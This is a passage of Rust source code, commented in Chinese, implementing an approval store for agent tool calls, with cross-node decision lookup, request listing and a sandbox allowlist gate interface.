        let key = (scope.clone(), fingerprint.to_string());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        t.adk_pending.remove(&key);
        t.adk_decisions.insert(key, approval);
        Ok(())
    }

    /// 取走 live 决定——完整 ToolApproval（含 message/edited_args）。本方法是
    /// take_approval override 的实现本体；take_decision 基于它回裸 decision。
    /// is_live 过滤原样保留（过期决定丢弃报 None）。镜像桥写入的 ask 答案文本 /
    /// Deny reason 经 message 到达 governed path（ToolApproval.message 语义 =
    /// "a response that stands in for the call's result"）。
    async fn take_approval(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<Option<adk_core::ToolApproval>> {
        let key = (scope.clone(), fingerprint.to_string());
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let now = chrono::Utc::now();
        Ok(t.adk_decisions
            .remove(&key)
            .filter(|approval| approval.is_live(now)))
    }

    /// 取走 live 决定的裸形态（消费语义）；过期决定丢弃报 None。基于 take_approval
    /// 取完整条目后只回 decision（单源取回，不重复实现 is_live 过滤）。
    ///
    /// has_decision 沿 trait 默认实现（指纹不在 pending 即报有决定）——框架注释
    /// "Override it when the store can answer exactly"：本 store 的窄面单轨形态
    /// （工具内确认停靠在服务未装配时不写宽 pending，决定只落窄等待表）无法从宽
    /// 视图精确回答，精确 override 会让恢复扫描（confirmation_decision_available）
    /// 对纯窄形态恒 false → 恢复轮永不重派（goal 集成测试实证）。默认推断在原生
    /// 主链同样正确：原生 decide 清 pending 写 decisions → true；未决 pending 在
    /// → false。过期决定残留的误报（重派取空再停靠一轮）自愈，与原生化前一致。
    async fn take_decision(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<Option<adk_core::ToolConfirmationDecision>> {
        Ok(self
            .take_approval(scope, fingerprint)
            .await?
            .map(|approval| approval.decision))
    }

    /// 恢复扫描门槛 override（NEW-1 跨节点决定收养——只读，消费不在此处）。
    ///
    /// 默认实现 = "指纹不在 adk pending 中即报有决定"（decide 清 pending 推断）。
    /// 本 store 的宽视图留内存（adk_pending/adk_decisions 为进程内 Tables）：集群
    /// 决定在**非执行节点**回填时（WSL 第三轮差分实验实证），决定节点的
    /// mirror_to_adk_view 反查不到执行节点的 pending 条目而空转——执行节点 pending
    /// 残留，默认口径恒 false → 恢复轮永不重派 held call，静默按普通续轮跑
    /// （deny 语义丢失，违反用户取消意图）。override 补窄表（共享 DB
    /// approval_pending——集群态跨节点事实源）：pending 残留且同 call_id 决定行
    /// 已写 → 跨节点已决，报 true 让框架重派 held call（工具重入经窄 take_decision
    /// 消费决定——deny 结果随工具错误/FunctionResponse 到达模型，锚形态
    /// tool_call_finished(isError:true)）。
    ///
    /// pending 不在沿默认 true：含原生 decide 清 pending 的同节点形态（镜像桥同步
    /// 清 pending 同此）与纯窄形态（服务未装配不写宽 pending——goal 集成测试依赖
    /// 恒 true）。governed 策略停靠形态（宽 pending 有、窄表无行——RequireApproval
    /// 不经窄等待表）查无决定行 → false，与默认口径一致（零回归）。只读不消费：
    /// 消费面在窄 take_decision（CAS 删行）与本节点消费侧收口。
    async fn has_decision(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) -> adk_core::Result<bool> {
        let call_id = {
            let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
            match t.adk_pending.get(&(scope.clone(), fingerprint.to_string())) {
                Some(slot) => slot.request.function_call_id.clone(),
                // pending 不在：默认口径（decide 清 pending / 纯窄形态）= 已决
                None => return Ok(true),
            }
        };
        let Some(call_id) = call_id else {
            // 无停靠调用 id 的纯请求形态：无窄表事实源可查，按未决（held 等待）
            return Ok(false);
        };
        // by_call 唯一约束全局唯一——寻址不带租户过滤（Task 2.1，与 take_decision 同款）
        let decided = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(call_id.as_str()))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_not_null())
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)
            .map_err(adk_store_err)?;
        Ok(decided.is_some())
    }

    /// ApprovalService 请求面：同 id 幂等创建，返回已存值。
    async fn create_request(
        &self,
        request: &adk_core::ApprovalRequest,
    ) -> adk_core::Result<adk_core::ApprovalRequest> {
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        Ok(t.requests
            .entry(request.id.clone())
            .or_insert_with(|| request.clone())
            .clone())
    }

    async fn get_request(&self, id: &str) -> adk_core::Result<Option<adk_core::ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        Ok(t.requests.get(id).cloned())
    }

    /// CAS 替换：存储版本等于 expected_version 才替换；缺失/版本不符写 nothing 返回 false。
    async fn replace_request(
        &self,
        request: &adk_core::ApprovalRequest,
        expected_version: u64,
    ) -> adk_core::Result<bool> {
        let mut t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        match t.requests.get(&request.id) {
            Some(stored) if stored.version == expected_version => {
                t.requests.insert(request.id.clone(), request.clone());
                Ok(true)
            }
            _ => Ok(false),
        }
    }

    /// 列举请求面：states/open_only/app/user/session 过滤，(created_at, id) 升序，
    /// after 游标，limit 截断。
    async fn list_requests(
        &self,
        query: &adk_core::ApprovalRequestQuery,
    ) -> adk_core::Result<Vec<adk_core::ApprovalRequest>> {
        let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
        let mut rows: Vec<adk_core::ApprovalRequest> = t
            .requests
            .values()
            .filter(|r| {
                (query.states.is_empty() || query.states.contains(&r.state))
                    && (!query.open_only || r.is_open())
                    && query
                        .app_name
                        .as_ref()
                        .is_none_or(|a| *a == r.scope.app_name)
                    && query.user_id.as_ref().is_none_or(|u| *u == r.scope.user_id)
                    && query
                        .session_id
                        .as_ref()
                        .is_none_or(|s| *s == r.scope.session_id)
                    && query.after.as_ref().is_none_or(|c| c.precedes(r))
            })
            .cloned()
            .collect();
        rows.sort_by(|a, b| (&a.created_at, &a.id).cmp(&(&b.created_at, &b.id)));
        rows.truncate(query.limit);
        Ok(rows)
    }

    /// V1 无操作（登记 deviations：跨节点委托仲裁延后）。
    async fn put_delegation(
        &self,
        _delegation: &adk_core::ApprovalDelegation,
    ) -> adk_core::Result<()> {
        Ok(())
    }

    /// V1 返回空集。
    async fn delegations_to(
        &self,
        _to: &adk_core::principal::SubjectRef,
    ) -> adk_core::Result<Vec<adk_core::ApprovalDelegation>> {
        Ok(Vec::new())
    }

    /// V1 恒 false（无可删项）。
    async fn delete_delegation(&self, _id: &str) -> adk_core::Result<bool> {
        Ok(false)
    }
}

/// 沙箱调度接入点（接口反转，同 audit 模式）：默认编译（无注入时）恒 false——
/// 装配层（Task 13）以 `sandbox` feature 开启的实现经 [`set_sandbox_gate`] 替换，
/// 保持 approval 对 sandbox 的弱依赖。
mod sandbox_gate {
    use super::SANDBOX_GATE;

    pub fn can_sandbox_with_cwd(tool: &str, cmd: &str, cwd: Option<&str>) -> bool {
        SANDBOX_GATE
            .get()
            .map(|g| g.can_sandbox_with_cwd(tool, cmd, cwd))
            .unwrap_or(false)
    }

    /// 会话感知 cwd 直判（item229 P1 worktree 基座·五注入点之五）：`session_id`
    /// 在场时实现方按会话 worktree 根集合校验 cwd（cwd=None 缺省落会话 worktree
    /// 真根），gate/会话缺席回落 [`can_sandbox_with_cwd`] 固定根语义。
    pub fn can_sandbox_with_cwd_session(
        tool: &str,
        cmd: &str,
        cwd: Option<&str>,
        session_id: Option<&str>,
    ) -> bool {
        match (SANDBOX_GATE.get(), session_id) {
            (Some(g), Some(sid)) => g.can_sandbox_with_cwd_for(tool, cmd, cwd, Some(sid)),
            _ => can_sandbox_with_cwd(tool, cmd, cwd),
        }
    }
}

/// 沙箱调度 gate 窄接口：白名单直判准入（实现方须完成复合命令先验与后端真沙箱
/// 判定——无 shell 元字符的单条命令 + 白名单命中 + wrap 产出 sandboxed=true 才可
/// 直判 Allow；Windows 占位 sandboxed=false 不得与白名单直放同时放开，ledger ⑥）。
pub trait SandboxGate: Send + Sync {
    fn can_sandbox(&self, tool: &str, cmd: &str) -> bool;

    /// 带 cwd 的白名单直判（默认回落 `can_sandbox`；实现方有 cwd 根绑定时覆写，
    /// 使 cwd 越界的命令不命中沙箱白名单直放）。
    fn can_sandbox_with_cwd(&self, tool: &str, cmd: &str, cwd: Option<&str>) -> bool {
        let _ = cwd;
        self.can_sandbox(tool, cmd)
    }

    /// 会话感知 cwd 直判（item229 P1 worktree 基座·五注入点之五，默认回落
    /// `can_sandbox_with_cwd`；实现方注入会话根解析器后覆写——cwd 校验按会话
    /// worktree 根集合，worktree 内 cwd 不再错失白名单直放）。
    fn can_sandbox_with_cwd_for(
        &self,
        tool: &str,
        cmd: &str,
        cwd: Option<&str>,
        session_id: Option<&str>,
    ) -> bool {
        let _ = session_id;
        self.can_sandbox_with_cwd(tool, cmd, cwd)
    }
}

static SANDBOX_GATE: OnceLock<Arc<dyn SandboxGate>> = OnceLock::new();

/// 装配期注入（Task 13 server-core，feature "sandbox"）：进程级单例，重复装配幂等
/// 忽略（gate 无状态——同进程测试多次 serve 的合法场景；一次进程只该有一份判定面）。
pub fn set_sandbox_gate(gate: Arc<dyn SandboxGate>) -> AppResult<()> {
    SANDBOX_GATE.get_or_init(move || gate);
    Ok(())
}
